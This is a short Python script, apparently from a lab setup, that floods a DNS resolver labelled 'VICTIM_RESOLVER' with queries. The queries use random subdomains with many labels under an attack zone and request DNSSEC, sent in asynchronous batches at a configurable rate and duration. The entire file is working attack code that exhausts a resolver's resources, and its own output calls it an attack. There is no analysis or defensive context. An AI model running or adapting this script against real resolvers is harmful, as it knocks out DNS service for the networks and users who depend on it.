#!/usr/bin/env python3
import asyncio
import random
import string
import time
import argparse
import socket
import dns.message
import dns.name
import dns.rdatatype

VICTIM_RESOLVER = "172.20.0.3"
ATTACK_ZONE = "attack.er"
RESOLVER_PORT = 53

# 1. CREATE THE SOCKET ONCE GLOBALLY
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)


async def send_queries(rate: int, duration: int, num_labels: int):
    interval = 1.0 / rate
    end_time = time.time() + duration
    sent = 0

    print(f"[*] Starting async attack: {rate} q/s for {duration}s")
    print(f"[*] Target: {VICTIM_RESOLVER}:53")

    labels_base = ".".join(["a"] * num_labels)
    batch_size = max(1, rate // 10)

    while time.time() < end_time:
        loop_start = time.time()

        for _ in range(batch_size):
            random_suffix = "".join(random.choices(string.ascii_lowercase, k=4))
            qname = f"{labels_base}.{random_suffix}.{ATTACK_ZONE}"

            # 2. USE DNSPYTHON (Much faster than Scapy for standard queries)
            msg = dns.message.make_query(qname, dns.rdatatype.A, want_dnssec=True)

            # 3. REUSE THE GLOBAL SOCKET
            sock.sendto(msg.to_wire(), (VICTIM_RESOLVER, RESOLVER_PORT))
            sent += 1

        elapsed = time.time() - loop_start
        await asyncio.sleep(max(0, 0.1 - elapsed))

        if sent % 500 < batch_size:
            print(f"[{sent:05d}] Sent batch...")

    print(f"[*] Attack complete. Total sent: {sent}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--rate", type=int, default=500)
    parser.add_argument("--duration", type=int, default=60)
    parser.add_argument("--labels", type=int, default=113)
    args = parser.parse_args()
    asyncio.run(send_queries(args.rate, args.duration, args.labels))
